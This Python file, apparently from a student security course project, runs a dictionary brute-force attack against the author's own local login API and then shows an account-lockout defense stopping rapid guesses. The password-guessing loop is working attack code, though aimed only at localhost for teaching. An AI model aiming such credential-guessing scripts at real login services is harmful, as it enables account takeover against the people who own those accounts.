"""
Part B — Online Brute Force Attack Script
IS Project: Attack your own login system

Usage:
    python brute_force_attack.py

Make sure app.py is running first:
    python app.py

This script:
1. Simulates a dictionary attack on the login API
2. Records how many attempts it took
3. Shows the defense (lockout) kicking in
"""

import requests
import time

# ─────────────────────────────────────────────────────────────
#  Config
# ─────────────────────────────────────────────────────────────

BASE_URL     = "http://127.0.0.1:5000/api/login"
TARGET_USER  = "alice"   # We know this username, trying to crack password

# Common password wordlist (dictionary attack)
WORDLIST = [
    "wrong1", "wrong2", "abc", "test123",
    "hello123",           # ← this is alice's actual password
    "password", "123456", "qwerty", "admin", "letmein",
]

DELAY_BETWEEN_ATTEMPTS = 0.3   # seconds (be polite to your own server)

# ─────────────────────────────────────────────────────────────
#  Attack Function
# ─────────────────────────────────────────────────────────────

def run_attack(username, wordlist, label="ATTACK"):
    print(f"\n{'='*60}")
    print(f"  {label}")
    print(f"  Target: {username}")
    print(f"  Wordlist size: {len(wordlist)} passwords")
    print(f"{'='*60}\n")

    attempt_num = 0

    for password in wordlist:
        attempt_num += 1
        payload = {"username": username, "password": password}

        try:
            resp = requests.post(BASE_URL, json=payload, timeout=5)
        except requests.exceptions.ConnectionError:
            print("❌ ERROR: Cannot connect. Is app.py running?")
            print("   Run: python app.py")
            return

        data = resp.json()

        if data.get("success"):
            print(f"  Attempt #{attempt_num:>3}: '{password:<20}' → ✅ SUCCESS! PASSWORD FOUND!")
            print(f"\n{'='*60}")
            print(f"  ✅ CRACKED in {attempt_num} attempt(s)")
            print(f"  Username : {username}")
            print(f"  Password : {password}")
            print(f"{'='*60}\n")
            return password

        elif data.get("message") == "locked":
            print(f"  Attempt #{attempt_num:>3}: '{password:<20}' → 🔒 ACCOUNT LOCKED!")
            print(f"\n{'='*60}")
            print(f"  🔒 BLOCKED by rate limiting after {attempt_num} attempt(s)")
            print(f"  Defense worked! Account is now locked.")
            print(f"{'='*60}\n")
            return None

        else:
            msg = data.get("message", "failed")
            print(f"  Attempt #{attempt_num:>3}: '{password:<20}' → ❌ {msg}")

        time.sleep(DELAY_BETWEEN_ATTEMPTS)

    print(f"\n{'='*60}")
    print(f"  ❌ Attack exhausted — password not found in wordlist")
    print(f"  Total attempts: {attempt_num}")
    print(f"{'='*60}\n")
    return None


# ─────────────────────────────────────────────────────────────
#  Main
# ─────────────────────────────────────────────────────────────

def main():
    print("\n" + "="*60)
    print("  IS PROJECT — PART B: ONLINE BRUTE FORCE ATTACK")
    print("="*60)
    print(f"\n  Target URL : {BASE_URL}")
    print(f"  Target User: {TARGET_USER}")

    # ── Phase 1: Attack WITHOUT defense (reset lockout first) ──
    print("\n\n📌 PHASE 1: Attack (lockout may activate)")
    print("   Resetting any existing lockout...")
    try:
        requests.get(f"http://127.0.0.1:5000/admin/reset-lockout/{TARGET_USER}")
    except:
        pass

    result = run_attack(TARGET_USER, WORDLIST, label="DICTIONARY ATTACK — alice")

    # ── Phase 2: Show defense blocking ──
    print("\n📌 PHASE 2: Rapid attack to trigger lockout defense")
    print("   Resetting lockout first...")
    try:
        requests.get(f"http://127.0.0.1:5000/admin/reset-lockout/{TARGET_USER}")
    except:
        pass

    wrong_passwords = ["wrong_a", "wrong_b", "wrong_c", "wrong_d", "wrong_e", "wrong_f", "wrong_g"]
    run_attack(TARGET_USER, wrong_passwords, label="RAPID WRONG PASSWORDS — triggers lockout")

    print("\n✅ Attack simulation complete.")
    print("   Check http://127.0.0.1:5000/admin/users for full attempt log.\n")


if __name__ == "__main__":
    main()
